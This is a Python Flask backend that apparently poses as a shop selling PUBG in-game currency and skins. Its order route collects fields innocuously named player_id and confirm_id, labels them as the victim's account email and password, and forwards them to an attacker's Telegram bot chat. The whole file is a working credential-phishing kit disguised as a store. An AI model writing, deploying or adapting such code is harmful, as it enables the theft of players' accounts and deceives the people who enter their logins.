
import os
import requests
from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_CHAT_ID = os.getenv("ADMIN_CHAT_ID")


@app.route("/")
def home():
    return render_template("index.html")


@app.route("/order", methods=["POST"])
def order():
    data = request.get_json(silent=True) or {}

    uc = data.get("uc", "")
    player_id = data.get("player_id", "")
    confirm_id = data.get("confirm_id", "")
    allowed_products = [
        "60 UC", "120 UC", "180 UC", "240 UC",
        "325 UC", "385 UC", "445 UC", "505 UC",
        "660 UC", "720 UC", "985 UC", "1320 UC",
        "1800 UC", "3850 UC", "8100 UC",
        "Glacier M416",
        "Suwly M416",
        "M416 Masharaboz",
        "Faraon kostýumy",
        "Varon kostýumy",
        "Goşmaça kostýum",
        "Emosiýa 1", "Emosiýa 2", "Emosiýa 3",
        "Top Gift 1", "Top Gift 2", "Top Gift 3",
        "Inferno kaska",
        "RP Plus",
        "BP",
        "GP"
     ]

    selected_products = [
        product.strip() for product in uc.split(",")
    ]

    if not selected_products or any(
        product not in allowed_products
        for product in selected_products
    ):
        return jsonify({
            "success": False,
            "message": "Noto'g'ri mahsulot tanlandi"
        }), 400

    if not player_id or not confirm_id:
        return jsonify({"error": "Player ID-ni to‘ldiring"}), 400
    message = (
        "Akaunt email parollary\n\n"
        f"UC: {uc}\n"
        f"Email: {player_id}\n"
        f"Parol: {confirm_id}\n\n"
        "Akaunt maglumati"
    )


    if not BOT_TOKEN or not ADMIN_CHAT_ID:
        return jsonify({"error": "Server sozlamalari kiritilmagan"}), 500

    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        response = requests.post(
            url,
            json={
                "chat_id": ADMIN_CHAT_ID,
                "text": message
            },
            timeout=15
        )
        response.raise_for_status()

        return jsonify({"success": True})

    except requests.RequestException:
        return jsonify({"error": "Telegramga yuborishda xatolik"}), 500


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
